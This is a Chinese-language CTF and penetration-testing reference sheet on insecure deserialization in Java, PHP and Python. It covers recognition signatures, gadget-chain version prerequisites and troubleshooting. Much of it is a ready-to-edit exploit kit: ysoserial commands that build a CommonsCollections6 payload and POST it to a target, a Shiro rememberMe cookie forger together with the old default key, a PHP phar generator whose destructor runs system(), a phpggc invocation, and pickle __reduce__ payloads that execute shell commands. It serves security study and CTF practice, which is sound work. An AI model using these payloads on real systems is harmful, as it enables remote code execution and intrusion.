---
id: deserialization-java-php-python
title: "反序列化：Java Gadget、PHP POP/Phar 与 Python Pickle"
category: 01-Web
subcategory: deserialization
granularity: payload
summary: "Java/PHP/Python 反序列化识别特征、Gadget 版本前提与 Payload 构造"
prerequisites:
  - "可控字节进入反序列化 sink（ObjectInputStream/unserialize/phar wrapper/pickle.loads 等）"
  - "Java 目标类路径包含完整 Gadget 依赖且 JDK/过滤器兼容；PHP 目标包含可用类与自动加载；Python 目标允许危险 GLOBAL/REDUCE 调用"
  - "代码执行/文件读取需目标 OS 权限、可写路径或网络出网；签名/加密包装器需对应密钥或绕过"
reliability: medium
tags: [deserialization, java, php, python, pickle, phar, ysoserial, phpggc, gadget-chain, jndi, shiro, cve-2016-4437, cve-2019-12422, rce]
sources:
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Insecure Deserialization/Java.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Insecure Deserialization/PHP.md"
  - "D:/MyMarkdown/CTF-Resources/PayloadsAllTheThings/Insecure Deserialization/Python.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/deserialization/phar-deserialization.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/deserialization/java-apache-shiro-rememberme.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/deserialization/java-transformers-to-rutime-exec-payload.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-web/server-side-deser.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| 目标 | 识别特征 | 常见 sink / 入口 | 先决条件 |
|---|---|---|---|
| Java 原生反序列化 | 二进制 `AC ED 00 05`；Base64 常以 `rO0` 开头；gzip+Base64 常见 `H4sIAAAAAAAAAJ` | `ObjectInputStream.readObject()`、RMI、JMX、缓存、`rememberMe` Cookie、`application/x-java-serialized-object` | 类路径有链所需类；JDK 版本匹配；未启用足以阻断链的 `ObjectInputFilter` |
| Apache Shiro | `rememberMe` Cookie 是 AES 加密后的 Java 序列化对象，Base64 为 `IV || ciphertext`（GCM 再带 tag） | `AbstractRememberMeManager` 在无 session 时解密并反序列化，发生在认证前 | 知道有效 `cipherKey`（旧版固定默认 key 或泄露的自定义 key）；Shiro 版本/模式匹配 |
| PHP `serialize` | `O:<len>:"Class":<n>:{...}`、`a:`、`s:`、`i:` 等文本结构 | `unserialize()`、session 反序列化、缓存/数据库字段 | 目标类已加载（或 autoload 可达）；魔术方法可形成 POP 链 |
| PHP Phar | `phar://` 文件流；Phar stub 必须含 `__HALT_COMPILER();`，metadata 为序列化数据 | `file_exists()`、`filesize()`、`file_get_contents()`、`getimagesize()` 等文件函数 | PHP `<8.0` 打开 phar 时自动反序列化 metadata（PHP 8 延迟到 `Phar::getMetadata()`）；有可用 Gadget 类；生成端关闭 `phar.readonly` |
| Python Pickle | 协议 2–5 常见 `80 02`/`80 04`/`80 05`；Base64 常见 `gASV`；文本协议 0/1 另有 GLOBAL/REDUCE opcode | `pickle.loads()`、`pickle.load()`、`_pickle.loads()`、`jsonpickle.decode()`、`joblib.load()`、`torch.load()` 等历史 sink | 反序列化逻辑允许危险可调用对象；若启用 `RestrictedUnpickler`，其 allowlist 不拦截所用类/函数 |
| Python YAML（补充） | `!!python/object/apply:` / `!!python/object/new:` | `yaml.load()`（非 SafeLoader）、`yaml.unsafe_load()` | PyYAML 6.0 起默认 `SafeLoader`；需确认代码显式使用不安全 Loader |

常见 Java 链及生成端/目标端前提：

| 链 | 依赖版本（以 ysoserial 常见构建为准） | JDK / 结构约束 | 用途 |
|---|---|---|---|
| URLDNS | 仅 JDK | `java.net.URL` 作为 `HashMap` key，重建时触发 `hashCode()` 解析域名；无需第三方库 | 只证明“发生反序列化/可解析域名”，证明不了 RCE |
| JRMPClient | 仅 JDK | 反序列化时连接指定 JRMP 端口；可做盲测/内网回连；远程类加载还受 JDK `trustURLCodebase` 等限制 | JNDI/RMI 路线入口 |
| CommonsCollections1 | commons-collections 3.1–3.2.1 | 依赖旧 JDK 的 `AnnotationInvocationHandler.readObject`；JDK 8u72 起该路径通常失效（社区常写 `<8u72`） | 经典 `Runtime.exec` 链 |
| CommonsCollections6 | commons-collections 3.1–3.2.1 | `HashSet -> TiedMapEntry -> LazyMap`，不依赖上述 JDK 旧行为，常见于 8u72+ | 高版本 JDK 的首选尝试 |
| CommonsCollections2/4 | commons-collections4 4.0 | 依赖 `TemplatesImpl`/`InvokerTransformer`；更高版本可能限制可序列化或 unsafe 反序列化，需匹配 | 字节码执行/绕过部分限制 |
| CommonsBeanutils1 | commons-beanutils 1.9.2、commons-collections 3.1、commons-logging 1.2 | 依赖 BeanComparator/TemplatesImpl；完整依赖必须在目标类路径 | 常见备用链 |
| Groovy1 | groovy 2.3.9 | 依赖 Groovy 运行时与 `ConvertedClosure`/`MethodClosure` 链 | 目标装 Groovy 时尝试 |
| Spring1/2 | spring-core 4.1.4.RELEASE 等（官方表列 Spring1 还含 spring-beans） | 依赖 Spring 对象图；不保证对每个 Spring 版本成立 | 常见组件链 |
| Apache Shiro `rememberMe` | 默认 key 漏洞 CVE-2016-4437（固定前 `<1.2.5`）；1.2.5 后未配置则随机 key | `<=1.4.1` 为 AES-CBC，`>=1.4.2` 改为 GCM；`<1.4.2` 另有 padding oracle CVE-2019-12422 | 预认证加密序列化 Cookie |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- Java 原生序列化在还原对象图时调用 `readObject()`、`readResolve()`、`validateObject()`、`Externalizable.readExternal()` 等；可序列化类的构造函数通常不执行，但第一个非可序列化父类的无参构造函数会执行。链的成功依赖目标类路径中“每一个类 + 版本 + JDK 内部类行为”同时成立，生成端的 JDK/依赖版本不能随便与实际目标错配。
- `ysoserial` 的依赖列在 PaTT 表里，是生成时常见版本，不代表所有目标版本都可用；`major` 库缺失、版本升级、shaded/relocated 包或 Java 模块访问限制都会断链。URLDNS 可用于无副作用探测；GadgetProbe 只能测类是否可加载，不能证明链可执行。
- Java 17+ 的强封装/模块系统会影响生成端反射以及部分链（例如 `TemplatesImpl`），常需 `--add-opens` 才能生成/验证；目标端更应关注 `JEP 290`（Java 9+）和 `JEP 415`（Java 17+）过滤器。若 `ObjectInputFilter` 显式拒绝或限深，换链不等于一定能绕。
- JNDI/RMI 路线（`JRMPClient` + `marshalsec`/LDAP/RMI 服务等）依赖目标出网、协议与 JDK 远程 codebase 配置；现代 JDK 默认关闭远程类加载，不能只凭 LDAP 回连就断言能执行任意类，后续常需本地 Gadget 或应用类路径上的可达工厂。
- Shiro 的 `rememberMe` 不是裸 Java 字节流：Cookie 是 `Base64(IV + AES-CBC(序列化数据))` 或 `Base64(IV + GCM ciphertext + GCM tag)`。先通过 `rememberMe=x` 是否回 `deleteMe` 识别 Shiro；再测试候选 key、模式与 `SimplePrincipalCollection` 空对象来做 key oracle。找错 key 或模式会让任何 payload 都失败。
- Shiro 1.2.5 起未配置的 rememberMe 管理器会生成随机 key，但大量应用仍硬编码或复制旧示例 key；应测试公开 key 列表和泄露的配置文件。CVE-2019-12422 的 padding oracle 仅适用于 `<1.4.2` 的 CBC 默认配置；1.4.2+ 的 GCM 不是同一攻击面。
- PHP `unserialize()` 不会调用 `__construct`，但会调用 `__wakeup`/`__unserialize`，对象销毁时会调用 `__destruct`，被字符串化/调用未定义方法时会触发 `__toString`/`__call`。POP 链必须从这些真实触发点倒推；目标类未加载会得到 `__PHP_Incomplete_Class` 或链断裂。
- PHP 序列化属性的字节长度必须精确包含可见性前缀中的 NUL：public 为 `s:<len>:"prop"`，protected 为 `\0*\0prop`，private 为 `\0ClassName\0prop`；长度是字节数，不是字符数。手改 payload 后必须同步修正长度，否则后续字段解析错位。PHP 7.4+ 还有 `__serialize`/`__unserialize`；`C:` 形式对应带 `Serializable` 接口的类。
- `phar://` 的关键版本差异：PHP `<8.0` 打开 phar 流会触发 metadata 反序列化；PHP `8.0+` 默认延迟，只有业务显式调用 `Phar::getMetadata()` 才触发。生成 phar 需 `-d phar.readonly=0` 或 `phar.readonly=0`；读取端不必关闭 `phar.readonly`。JPEG 头部只是 stub 前缀，并不构造完全合法图片。
- Python `pickle` 是可执行栈式虚拟机：`GLOBAL` 导入 callable，`REDUCE` 调用它；`__reduce__` 只是构造这种 opcode 流的便捷方式。不存在“安全解码不可信 pickle”的通用模式；`RestrictedUnpickler` 必须限制模块/名称，且仍要防止通过已允许类间接调用。`os.system` 的 stdout 不会返回给应用，需用返回值函数或无回显外带。
- 编码/封装层层数必须对齐：Base64、URL 编码、gzip、字节序、HMAC/加密 Cookie 都可能包裹真实序列化字节；先解码到能匹配魔数/结构的层，再生成对应 wrapper。不要把 `gzip` 后的 `H4sI...` 直接当 `pickle` 或 Java 原始流送进去。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```bash
# Java：先用 URLDNS 证明类路径无关的反序列化入口，再按依赖版本选择链
java -jar ysoserial.jar URLDNS 'http://OAST_DOMAIN/' > urldns.ser
java -jar ysoserial.jar CommonsCollections6 'id' > cc6.ser
curl -sS -X POST 'http://TARGET/api' \
  -H 'Content-Type: application/x-java-serialized-object' \
  --data-binary @cc6.ser
# Base64 包装入口时：base64 -w0 cc6.ser，或按目标要求的 gzip/加密格式再封装
```

```python
# Shiro rememberMe：CBC 用于 <=1.4.1，GCM 用于 >=1.4.2
# 用法：python3 shiro_cookie.py <base64-key> payload.ser [cbc|gcm]
import base64, os, sys
from Crypto.Cipher import AES
key = base64.b64decode(sys.argv[1])
data = open(sys.argv[2], "rb").read()
mode = sys.argv[3] if len(sys.argv) > 3 else "cbc"
iv = os.urandom(16)
if mode == "cbc":
    pad = 16 - len(data) % 16
    out = iv + AES.new(key, AES.MODE_CBC, iv).encrypt(data + bytes([pad]) * pad)
else:
    ct, tag = AES.new(key, AES.MODE_GCM, nonce=iv).encrypt_and_digest(data)
    out = iv + ct + tag
print("rememberMe=" + base64.b64encode(out).decode())
```

```bash
# 可选候选 key；用之后观察是否仍回 deleteMe，以区分错误 key 与类不匹配
# old Shiro default key: kPH+bIxk5D2deZiIxcaaaA==
# 发送：curl -s -H "Cookie: rememberMe=<value>" 'http://TARGET/'
```

```php
<?php
// 生成端需：php -d phar.readonly=0 make_phar.php
class AnyClass {
    public $data = null;
    public function __construct($data) { $this->data = $data; }
    function __destruct() { system($this->data); }
}
$p = new Phar('poc.phar');
$p->startBuffering();
$p->addFromString('a.txt', 'x');
$p->setStub("\xff\xd8\xff\n<?php __HALT_COMPILER(); ?>");
$p->setMetadata(new AnyClass('id'));
$p->stopBuffering();
// 注意：本生成脚本结束时也会在本机触发一次 destructor，建议隔离运行
?>
```

```php
// 读取端触发：PHP <8.0 打开 phar 流自动反序列化；PHP 8.x 需目标显式 getMetadata()
file_exists("phar:///var/www/html/uploads/poc.phar");
// 或用现成链批量生成：
// phpggc Monolog/RCE1 system 'id' -p phar -o /tmp/poc.phar
```

```python
# Python pickle：os.system 不返回命令输出；需回显可换 subprocess.check_output
import base64, os, pickle, subprocess
class RCE:
    def __reduce__(self):
        return (os.system, ("id",))
# 返回输出到反序列化结果的版本：
class RCE_OUT:
    def __reduce__(self):
        return (subprocess.check_output, (["id"],))
payload = base64.b64encode(pickle.dumps(RCE(), protocol=4)).decode()
print(payload)  # 放进 Cookie/参数/缓存字段，按目标 Base64 解码层数调整
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 翻车现象 | 根因 | 直接修法 |
|---|---|---|
| Java 抛 `ClassNotFoundException`/`InvalidClassException`，或完全无副作用 | 目标缺少 Gadget 依赖、版本不匹配、JDK 行为不同，或被 `ObjectInputFilter` 阻断 | 用 URLDNS/GadgetProbe 验证入口与类路径；按目标依赖版本换链；核对 JDK 与过滤器配置 |
| Shiro payload 无论换什么都回 `deleteMe` | key 错、CBC/GCM 模式不对、Cookie 编码少/多了 IV 或 tag，或 payload 不是可反序列化图 | 用 key oracle 验证 key/模式；确认 Cookie 是 `Base64(IV||密文)`；在生成环境用相同 Shiro 版本复现 |
| PHP `phar://` 没触发或只报文件不存在 | PHP 8 延迟 metadata、`phar.readonly`/路径权限问题、目标没有 Gadget 类，或业务未调用 `getMetadata()` | 先确认 PHP 版本与触发函数；PHP 8 找显式 metadata sink；检查 `phar://` 是否被 `allow_url_fopen`/路径白名单限制 |
| Pickle 解析了但命令不执行/无输出 | 目标使用 `RestrictedUnpickler` 限制 GLOBAL；或目标只读取返回对象而不展示 stdout | 检查允许的模块/函数；换用返回 str/bytes 的 `subprocess.check_output`；无回显时改用 DNS/HTTP 外带 |
| Base64/压缩/签名层解码失败 | 混淆层数或魔数判断错误；把 gzip 后的字节直接输入 unpickle；Cookie/Token 还带 HMAC 签名 | 先做解码矩阵（raw/Base64/URL/gzip/加密），匹配魔数后再生成；不要把“生成端可用格式”当成所有 Sink 的格式 |
